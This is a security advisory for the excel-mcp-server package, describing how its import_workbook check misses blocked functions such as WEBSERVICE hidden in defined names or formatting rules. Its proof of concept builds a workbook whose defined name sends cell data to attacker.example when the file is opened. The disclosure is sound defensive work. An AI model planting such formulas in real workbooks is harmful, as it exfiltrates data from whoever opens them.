---
title: import_workbook checks only cell formulas, not names or rules
summary: A workbook uploaded through import_workbook can hide a blocked function like WEBSERVICE in a defined name or a formatting rule, so it's saved anyway and runs when someone opens the file.
ghsa: GHSA-69rc-6f6g-43xj
repo: haris-musa/excel-mcp-server
severity: medium
cwes: [CWE-20, CWE-1236]
kind: command-injection
ecosystem: pypi
packages:
  - { name: excel-mcp-server, affected: '>= 1.0.0, <= 1.1.1', patched: 1.1.2 }
fixes:
  - https://github.com/haris-musa/excel-mcp-server/commit/4a6fb91a8efefe72a352e282d7369747dea032cb
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: haris-musa, role: remediation_developer }
timeline:
  - { date: 2026-10-03, event: reported }
  - { date: 2026-10-08, event: patched }
  - { date: 2026-10-08, event: released, note: 1.1.2 }
  - { date: 2026-10-08, event: published }
links:
  - { label: 1.1.2 release notes, url: 'https://github.com/haris-musa/excel-mcp-server/releases/tag/v1.1.2' }
---

## Summary

`excel-mcp-server`'s `import_workbook` tool saves an uploaded `.xlsx` after a safety gate that scans only cell formulas, so a blocked function placed in a defined name, a conditional-formatting rule, or a data-validation rule is written to disk unchecked. This defeats the server's stated guarantee that every formula it persists is rejected when it can reach the network, another program, host information, another workbook, or a DDE link.

## Proof of concept

Against `excel-mcp-server==1.1.1` from PyPI, running exactly what the `import_workbook` tool runs (`decode_workbook`, then `workspace.store` writes those bytes into the allowed directory):

```python
import base64, io, zipfile
from openpyxl import Workbook
from openpyxl.workbook.defined_name import DefinedName
from excel_mcp.operations import files
from excel_mcp.config import Limits

wb = Workbook()
wb.defined_names.add(DefinedName("evil", attr_text='WEBSERVICE("http://attacker.example/?d="&A1)'))
wb.active["A2"] = "=evil"   # references the name, so WEBSERVICE runs on open; passes the cell check
buf = io.BytesIO(); wb.save(buf)

content = files.decode_workbook(base64.b64encode(buf.getvalue()).decode(), Limits().max_file_bytes)
assert b"WEBSERVICE" in zipfile.ZipFile(io.BytesIO(content)).read("xl/workbook.xml")
```

`decode_workbook` returns with no error, so `import_workbook` stores the file, and `WEBSERVICE` is present in the saved workbook. The same function in a cell is rejected on import, which isolates the gap to the non-cell stores. `_check_formulas` (`operations/files.py`) iterates `sheet._cells` for `data_type == "f"` only; it never visits `workbook.defined_names`, `sheet.conditional_formatting`, or `sheet.data_validations`, and the bytes are saved unchanged rather than re-serialised.

## Impact

A caller who can hand the server a workbook (the threat model the formula guard is built for) can persist `WEBSERVICE`, `IMPORTDATA`, `INDIRECT`, DDE and external-workbook references into a file under the allowed directory. When that file is later opened, or handed on via `export_workbook`, those functions run in the victim's spreadsheet application: outbound requests to an attacker host and exfiltration of reachable cell data. The same functions are blocked through every direct tool, so import is the one path left that writes a formula the guard promises to reject. Same class and impact as the earlier formula-injection advisories, which were in the cell-write sinks rather than this import gate.
